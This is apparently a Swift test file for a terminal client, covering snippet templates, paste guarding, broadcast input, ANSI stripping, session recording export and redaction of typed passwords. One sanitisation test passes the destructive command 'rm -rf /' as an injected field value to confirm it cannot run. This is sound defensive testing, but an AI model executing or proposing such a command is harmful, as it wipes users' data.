        #expect(analysis.lineCount == 50)
        #expect(analysis.preview.split(separator: "\n").count == 5)
        #expect(analysis.previewIsTruncated)

        let wide = PasteGuard.analyse(String(repeating: "x", count: 500), previewColumns: 40)
        #expect(wide.preview.count <= 41)
    }

    @Test("Empty text is nothing to confirm")
    func empty() {
        let analysis = PasteGuard.analyse("")
        #expect(analysis.lineCount == 0)
        #expect(!analysis.requiresConfirmation(confirmMultiline: true))
    }
}

@Suite("Snippet templates")
struct SnippetTemplateTests {
    @Test("Placeholders are found in order, once each")
    func finding() {
        let template = SnippetTemplate("scp {{file}} {{user}}@{{host}}:/tmp && echo {{file}}")
        #expect(template.placeholders.map(\.name) == ["file", "user", "host"])
        #expect(template.hasPlaceholders)
    }

    @Test("A body with no placeholders needs no form")
    func plain() {
        let template = SnippetTemplate("df -h")
        #expect(!template.hasPlaceholders)
        #expect(template.expand([:]) == "df -h")
    }

    @Test("Values fill every use of a name")
    func filling() {
        let template = SnippetTemplate("cp {{f}} {{f}}.bak")
        #expect(template.expand(["f": "app.conf"]) == "cp app.conf app.conf.bak")
    }

    @Test("A default is used when no value is given")
    func defaults() {
        let template = SnippetTemplate("tail -n {{lines:100}} {{path}}")
        #expect(template.placeholders.first?.defaultValue == "100")
        #expect(template.expand(["path": "/var/log/syslog"]) == "tail -n 100 /var/log/syslog")
        #expect(template.expand(["path": "x", "lines": "5"]) == "tail -n 5 x")
    }

    @Test("A missing value with no default becomes nothing")
    func missing() {
        #expect(SnippetTemplate("echo {{what}}!").expand([:]) == "echo !")
    }

    @Test("An escaped opener is literal text")
    func escaping() {
        let template = SnippetTemplate("echo \\{{not a placeholder}} {{real}}")
        #expect(template.placeholders.map(\.name) == ["real"])
        #expect(template.expand(["real": "ok"]) == "echo {{not a placeholder}} ok")
    }

    @Test("Shell and awk braces are not mistaken for placeholders")
    func shellBraces() {
        for body in ["echo ${HOME}", "awk '{print $1}'", "echo {{ $x }}", "echo {{}}", "echo {{a.b}}", "echo {{unterminated"] {
            #expect(!SnippetTemplate(body).hasPlaceholders, "\(body)")
            #expect(SnippetTemplate(body).expand([:]) == body, "\(body)")
        }
    }

    @Test("A value can never inject a command or an escape sequence")
    func sanitised() {
        let template = SnippetTemplate("echo {{msg}}")
        #expect(template.expand(["msg": "hi\nrm -rf /"]) == "echo hi rm -rf /")
        #expect(template.expand(["msg": "hi\r\nrm"]) == "echo hi  rm")
        #expect(template.expand(["msg": "a\u{1B}[31mb"]) == "echo a[31mb")
        #expect(template.expand(["msg": "bell\u{07}x\u{7F}"]) == "echo bellx")
        #expect(SnippetTemplate.sanitise("tab\there") == "tab\there")
    }

    @Test("Sending a snippet types Return for line breaks, and a final Return if asked")
    func bytes() {
        let template = SnippetTemplate("cd /tmp\nls")
        #expect(String(decoding: template.bytes(values: [:], sendNewline: true), as: UTF8.self) == "cd /tmp\rls\r")
        #expect(String(decoding: template.bytes(values: [:], sendNewline: false), as: UTF8.self) == "cd /tmp\rls")
        #expect(String(decoding: SnippetTemplate("ls\n").bytes(values: [:], sendNewline: true), as: UTF8.self) == "ls\r",
                "no doubled Return")
    }
}

@Suite("Snippet search and scope")
struct SnippetSearchTests {
    typealias C = SnippetSearch.Candidate
    private let hostA = UUID(), hostB = UUID()

    @Test("A global snippet applies everywhere; a scoped one only to its hosts")
    func scoping() {
        let list = [C(title: "global", body: "x"), C(title: "only A", body: "y", scopeHostIDs: [hostA])]
        #expect(SnippetSearch.rank("", in: list, for: hostA).map(\.title) == ["global", "only A"])
        #expect(SnippetSearch.rank("", in: list, for: hostB).map(\.title) == ["global"])
        #expect(SnippetSearch.rank("", in: list, for: nil).map(\.title) == ["global"])
    }

    @Test("Title beats tag beats body")
    func weighting() {
        let list = [
            C(title: "cleanup", body: "docker prune"),
            C(title: "Docker prune", body: "x"),
            C(title: "misc", body: "x", tags: ["docker"]),
        ]
        #expect(SnippetSearch.rank("docker", in: list, for: nil).map(\.title) == ["Docker prune", "misc", "cleanup"])
    }

    @Test("Every word must match something")
    func allWords() {
        let list = [C(title: "restart nginx", body: "sudo systemctl restart nginx"), C(title: "restart api", body: "x")]
        #expect(SnippetSearch.rank("restart nginx", in: list, for: nil).map(\.title) == ["restart nginx"])
        #expect(SnippetSearch.rank("restart zzz", in: list, for: nil).isEmpty)
    }
}

@Suite("Broadcast targets")
struct BroadcastTests {
    private let a = UUID(), b = UUID(), c = UUID(), d = UUID()

    @Test("Typing in a member reaches the other members, in pane order")
    func mirrors() {
        #expect(Broadcast.targets(from: a, set: [a, b, c], tabPanes: [a, b, c, d]) == [b, c])
        #expect(Broadcast.targets(from: c, set: [a, b, c], tabPanes: [a, b, c, d]) == [a, b])
    }

    @Test("Typing in a pane that is not in the set reaches nobody else")
    func leftOut() {
        #expect(Broadcast.targets(from: d, set: [a, b], tabPanes: [a, b, c, d]).isEmpty)
    }

    @Test("Panes from other tabs are never targeted")
    func tabBoundary() {
        #expect(Broadcast.targets(from: a, set: [a, b, c], tabPanes: [a, b]) == [b])
    }

    @Test("Group text goes to the whole set, or just the source when it is outside it")
    func recipients() {
        #expect(Broadcast.recipients(from: a, set: [a, c], tabPanes: [a, b, c]) == [a, c])
        #expect(Broadcast.recipients(from: b, set: [a, c], tabPanes: [a, b, c]) == [b])
    }

    @Test("Toggling adds and removes, and pruning forgets closed panes")
    func setOps() {
        #expect(Broadcast.toggle(a, in: [b]) == [a, b])
        #expect(Broadcast.toggle(a, in: [a, b]) == [b])
        #expect(Broadcast.pruned([a, b, c], panes: [a, c]) == [a, c])
    }
}

@Suite("Plain-text rendering")
struct ANSITextTests {
    private func plain(_ text: String) -> String { ANSIText.plain(from: Array(text.utf8)) }

    @Test("Colours and cursor movement are removed, text is kept")
    func escapes() {
        #expect(plain("\u{1B}[31mred\u{1B}[0m and \u{1B}[1;32mgreen\u{1B}[0m") == "red and green")
        #expect(plain("a\u{1B}[2Kb\u{1B}[10;5Hc") == "abc")
    }

    @Test("Window titles and other string sequences vanish entirely")
    func stringSequences() {
        #expect(plain("\u{1B}]0;user@host: ~\u{07}$ ls") == "$ ls")
        #expect(plain("\u{1B}]8;;http://x\u{1B}\\link\u{1B}]8;;\u{1B}\\") == "link")
    }

    @Test("Line endings become newlines")
    func lineEndings() {
        #expect(plain("one\r\ntwo\r\n") == "one\ntwo\n")
    }

    @Test("A progress bar that rewrites its line leaves its last state")
    func carriageReturn() {
        #expect(plain("10%\r50%\r100%\ndone\n") == "100%\ndone\n")
        #expect(plain("abcdef\rXY\n") == "XYcdef\n")
    }

    @Test("Backspace erases")
    func backspace() {
        #expect(plain("helo\u{08}lo") == "hello".replacingOccurrences(of: "hello", with: "hello"))
        #expect(plain("ab\u{08}c") == "ac")
    }

    @Test("Tabs expand to the next stop, other controls are dropped")
    func tabsAndControls() {
        #expect(plain("a\tb") == "a       b")
        #expect(plain("bell\u{07}ing") == "belling")
    }

    @Test("Multi-byte text survives")
    func unicode() {
        #expect(plain("café ✓ 日本") == "café ✓ 日本")
    }

    @Test("A character set designation does not leak a stray character")
    func charset() {
        #expect(plain("\u{1B}(Bhello") == "hello")
    }

    @Test("A whole session's output joins into one text")
    func joined() {
        let events: [RecordingEvent] = [
            .output(offsetMS: 0, bytes: Array("$ ".utf8)),
            .input(offsetMS: 10, bytes: Array("ls\r".utf8)),
            .output(offsetMS: 20, bytes: Array("ls\r\nfile\r\n".utf8)),
        ]
        #expect(ANSIText.plainText(of: events) == "$ ls\nfile\n", "input events are not output")
    }
}

@Suite("UTF-8 chunking")
struct UTF8ChunkerTests {
    @Test("A character split across two chunks is not corrupted")
    func split() {
        var chunker = UTF8Chunker()
        let bytes = Array("é日🙂".utf8)
        // Feed one byte at a time, the worst case.
        let text = bytes.map { chunker.feed([$0]) }.joined()
        #expect(text == "é日🙂")
    }

    @Test("Plain ASCII passes straight through")
    func ascii() {
        var chunker = UTF8Chunker()
        #expect(chunker.feed(Array("hello".utf8)) == "hello")
    }

    @Test("Invalid bytes become the replacement character rather than being dropped")
    func invalid() {
        var chunker = UTF8Chunker()
        #expect(chunker.feed([0x61, 0xFF, 0x62]) == "a\u{FFFD}b")
    }
}

@Suite("asciicast export")
struct AsciicastTests {
    private func log(_ events: [RecordingEvent], recordsInput: Bool = false) -> RecordingContents {
        RecordingContents(
            meta: RecordingMeta(hostName: "prod", hostname: "prod.example.com", username: "deploy",
                                 startedAt: Date(timeIntervalSince1970: 1_700_000_000), columns: 100, rows: 30,
                                 recordsInput: recordsInput),
            events: events, isComplete: true
        )
    }

    private func lines(_ text: String) -> [Any] {
        text.split(separator: "\n").map { try! JSONSerialization.jsonObject(with: Data($0.utf8), options: [.fragmentsAllowed]) }
    }

    @Test("The header describes the terminal")
    func header() throws {
        let parsed = lines(AsciicastExport.render(log([])))
        let header = try #require(parsed.first as? [String: Any])
        #expect(header["version"] as? Int == 2)
        #expect(header["width"] as? Int == 100 && header["height"] as? Int == 30)
        #expect(header["timestamp"] as? Int == 1_700_000_000)
        #expect((header["env"] as? [String: String])?["TERM"] == "xterm-256color")
        #expect(header["title"] as? String == "deploy@prod.example.com")
    }

    @Test("Output is [seconds, \"o\", text] and keeps escape sequences")
    func outputEvents() throws {
        let parsed = lines(AsciicastExport.render(log([
            .output(offsetMS: 0, bytes: Array("\u{1B}[32mok\u{1B}[0m\r\n".utf8)),
            .output(offsetMS: 1500, bytes: Array("done".utf8)),
        ])))
        let first = try #require(parsed[1] as? [Any])
        #expect(first[1] as? String == "o")
        #expect(first[2] as? String == "\u{1B}[32mok\u{1B}[0m\r\n")
        let second = try #require(parsed[2] as? [Any])
        #expect((second[0] as? Double) == 1.5)
    }

    @Test("A multi-byte character split across two recorded reads is rejoined")
    func splitCharacters() throws {
        let bytes = Array("✓".utf8)
        let text = AsciicastExport.render(log([
            .output(offsetMS: 0, bytes: Array(bytes[..<1])),
            .output(offsetMS: 5, bytes: Array(bytes[1...])),
        ]))
        #expect(text.contains("✓"))
        #expect(!text.contains("\u{FFFD}"))
    }

    @Test("Input is exported only when it was recorded, and redacted input never is")
    func inputHandling() throws {
        let parsed = lines(AsciicastExport.render(log([
            .input(offsetMS: 1, bytes: Array("ls\r".utf8)),
            .inputRedacted(offsetMS: 2, byteCount: 9),
        ], recordsInput: true)))
        #expect(parsed.count == 2)
        let event = try #require(parsed[1] as? [Any])
        #expect(event[1] as? String == "i")
    }

    @Test("Resizes are recorded")
    func resizes() throws {
        let parsed = lines(AsciicastExport.render(log([.resize(offsetMS: 10, columns: 120, rows: 40)])))
        let event = try #require(parsed[1] as? [Any])
        #expect(event[1] as? String == "r" && event[2] as? String == "120x40")
    }
}

@Suite("Input redaction")
struct InputRedactorTests {
    private func out(_ text: String) -> [UInt8] { Array(text.utf8) }

    @Test("Ordinary typing is recorded")
    func ordinary() {
        var redactor = InputRedactor()
        redactor.observeOutput(out("deploy@host:~$ "))
        let (recordable, withheld) = redactor.filterInput(out("ls -la\r"))
        #expect(recordable == out("ls -la\r") && withheld == 0)
    }

    @Test("What is typed after a password prompt is withheld, up to the Return")
    func passwordPrompt() {
        var redactor = InputRedactor()
        redactor.observeOutput(out("[sudo] password for deploy: "))
        #expect(redactor.isSuppressing)

        let secret = redactor.filterInput(out("hunter2"))
        #expect(secret.recordable.isEmpty && secret.withheld == 7)

        let rest = redactor.filterInput(out("!\rls\r"))
        #expect(rest.recordable == out("ls\r"), "only what follows the Return is ordinary input again")
        #expect(rest.withheld == 2)
        #expect(!redactor.isSuppressing)
    }

    @Test("A secret arriving in several keystrokes is withheld throughout")
    func keystrokeByKeystroke() {
        var redactor = InputRedactor()
        redactor.observeOutput(out("Password: "))
        for character in "s3cret" {
            #expect(redactor.filterInput(out(String(character))).recordable.isEmpty)
        }
        #expect(redactor.filterInput(out("\r")).recordable.isEmpty)
        #expect(!redactor.isSuppressing)
    }

    @Test("Passphrases, codes and PINs are treated as secrets too")
    func otherSecrets() {
        for prompt in ["Enter passphrase for key '/home/u/.ssh/id_ed25519': ", "Verification code: ",
                       "Enter PIN: ", "Enter OTP:", "Duo passcode or option (1-3): "] {
            var redactor = InputRedactor()
            redactor.observeOutput(out(prompt))
            #expect(redactor.isSuppressing, "\(prompt)")
        }
    }

    @Test("A prompt split across reads and wrapped in colour is still recognised")
    func splitPrompt() {
        var redactor = InputRedactor()
        redactor.observeOutput(out("\u{1B}[1mPass"))
        redactor.observeOutput(out("word:\u{1B}[0m "))
        #expect(redactor.isSuppressing)
    }

    @Test("Mentioning a password in ordinary output is not a prompt")
    func notEveryMention() {
        var redactor = InputRedactor()
        redactor.observeOutput(out("Your password has been changed successfully.\r\n$ "))
        #expect(!redactor.isSuppressing)
    }
}

@Suite("Recording retention and replay timing")
struct RecordingRetentionTests {
    private let now = Date(timeIntervalSince1970: 1_800_000_000)
    private func entry(_ id: String, daysOld: Double, size: Int = 1_000) -> RecordingRetention.Entry {
        .init(id: id, modified: now.addingTimeInterval(-daysOld * 86_400), size: size)
    }

    @Test("Logs older than the limit are removed")
    func byAge() {
        let doomed = RecordingRetention.expired([entry("old", daysOld: 40), entry("new", daysOld: 2)], now: now, maxAgeDays: 30, maxTotalBytes: 0)
        #expect(doomed == ["old"])
    }

    @Test("Zero days keeps recordings forever")
    func foreverKept() {
        #expect(RecordingRetention.expired([entry("ancient", daysOld: 9_999)], now: now, maxAgeDays: 0, maxTotalBytes: 0).isEmpty)
    }

    @Test("Over the size cap, the oldest go first until the rest fit")
    func bySize() {
        let list = [entry("a", daysOld: 5, size: 400), entry("b", daysOld: 3, size: 400), entry("c", daysOld: 1, size: 400)]
        #expect(RecordingRetention.expired(list, now: now, maxAgeDays: 0, maxTotalBytes: 900) == ["a"])
        #expect(RecordingRetention.expired(list, now: now, maxAgeDays: 0, maxTotalBytes: 500) == ["a", "b"])
    }

    @Test("Age and size limits combine without counting a log twice")
    func combined() {
        let list = [entry("old", daysOld: 60, size: 900), entry("b", daysOld: 3, size: 500), entry("c", daysOld: 1, size: 500)]
        let doomed = RecordingRetention.expired(list, now: now, maxAgeDays: 30, maxTotalBytes: 600)
        #expect(doomed == ["old", "b"])
    }

    @Test("Long idle gaps are shortened in replay, order is kept")
    func compression() {
        let events: [RecordingEvent] = [
            .output(offsetMS: 0, bytes: [1]), .output(offsetMS: 200, bytes: [2]),
            .output(offsetMS: 60_000, bytes: [3]), .output(offsetMS: 60_100, bytes: [4]),
        ]
        #expect(ReplayTimeline.compressed(events, maxGapMS: 1_500) == [0, 200, 1_700, 1_800])
    }
}

@MainActor
final class RecordingSink: ReplaySink {
    var fed: [[UInt8]] = []
    var resets = 0
    func replayFeed(_ bytes: [UInt8]) { fed.append(bytes) }
    func replayReset() { resets += 1; fed = [] }
    var text: String { String(decoding: fed.flatMap { $0 }, as: UTF8.self) }
}

@MainActor
@Suite("Replay player")
struct ReplayPlayerTests {
    private func events() -> [RecordingEvent] {
        [
            .output(offsetMS: 0, bytes: Array("a".utf8)),
            .input(offsetMS: 50, bytes: Array("x".utf8)),
            .output(offsetMS: 100, bytes: Array("b".utf8)),
            .output(offsetMS: 90_000, bytes: Array("c".utf8)),     // after a long pause
        ]
    }

    private func player(_ sink: RecordingSink) -> ReplayPlayer {
        let player = ReplayPlayer(events: events())
        player.sink = sink
        return player
    }

    @Test("Only output is replayed, and a long pause is shortened")
    func timeline() {
        let player = ReplayPlayer(events: events(), maxGapMS: 1_500)
        #expect(player.duration == 1_600, "100 ms + one 1.5 s gap, not 90 s")
    }

    @Test("Instant playback shows everything, in order")
    func instant() async throws {
        let sink = RecordingSink()
        let player = player(sink)
        player.speed = 0
        player.play()
        try await Task.sleep(for: .milliseconds(100))
        #expect(sink.text == "abc")
        #expect(!player.isPlaying && player.isAtEnd)
    }

    @Test("Seeking resets the screen and shows the output up to that moment")
    func seeking() {
        let sink = RecordingSink()
        let player = player(sink)
        player.seek(toMS: 150)
        #expect(sink.resets == 1)
        #expect(sink.text == "ab")
        #expect(player.position == 150)

        player.seek(toMS: 0)
        #expect(sink.text == "a", "going backwards starts again from the beginning")
        player.seek(toMS: 99_999)
        #expect(sink.text == "abc")
    }

    @Test("Pausing stops playback where it is")
    func pausing() async throws {
        let sink = RecordingSink()
        let player = player(sink)
        player.speed = 1
        player.play()
        try await Task.sleep(for: .milliseconds(30))
        player.pause()
        let shown = sink.text
        try await Task.sleep(for: .milliseconds(250))
        #expect(sink.text == shown, "nothing more appears while paused")
        #expect(!player.isPlaying)
    }

    @Test("Playing at the end starts again from the beginning")
    func replaysFromEnd() async throws {
        let sink = RecordingSink()
        let player = player(sink)
        player.speed = 0
        player.play()
        try await Task.sleep(for: .milliseconds(100))
        player.play()
        try await Task.sleep(for: .milliseconds(100))
        #expect(sink.text == "abc")
        #expect(sink.resets >= 1)
    }

    @Test("A log with no output has nothing to play")
    func empty() {
        let player = ReplayPlayer(events: [.input(offsetMS: 1, bytes: [1])])
        #expect(player.duration == 0 && player.isAtEnd)
    }

    @Test("Seeking while playing keeps playing from the new position")
    func seekWhilePlaying() async throws {
        let sink = RecordingSink()
        let player = player(sink)
        player.speed = 0
        player.seek(toMS: 0)
        player.play()
        player.seek(toMS: 100)
        try await Task.sleep(for: .milliseconds(100))
        #expect(sink.text == "abc")
    }
}


@Suite("Moving between panes by direction")
struct PaneDirectionTests {
    // a on the left; b above c on the right.
    private let a = UUID(), b = UUID(), c = UUID()
    private var layout: PaneLayout {
        PaneLayout(leaf: a).splitting(a, axis: .horizontal, with: b).splitting(b, axis: .vertical, with: c)
    }

    @Test("Each direction finds the pane drawn on that side")
    func directions() {
        #expect(layout.neighbor(of: b, toward: .left) == a)
        #expect(layout.neighbor(of: c, toward: .left) == a)
        #expect(layout.neighbor(of: c, toward: .up) == b)
        #expect(layout.neighbor(of: b, toward: .down) == c)
        // a touches both b and c equally: the top one, every time.
        #expect(layout.neighbor(of: a, toward: .right) == b)
    }

    @Test("At an edge there is nothing, and it does not wrap")
    func edges() {
        #expect(layout.neighbor(of: a, toward: .left) == nil)
        #expect(layout.neighbor(of: a, toward: .up) == nil)
        #expect(layout.neighbor(of: b, toward: .up) == nil)
        #expect(layout.neighbor(of: c, toward: .down) == nil)
        #expect(layout.neighbor(of: b, toward: .right) == nil)
        #expect(PaneLayout(leaf: a).neighbor(of: a, toward: .right) == nil)
    }

    @Test("An unknown pane has no neighbours")
    func unknown() {
        #expect(layout.neighbor(of: UUID(), toward: .left) == nil)
    }
}
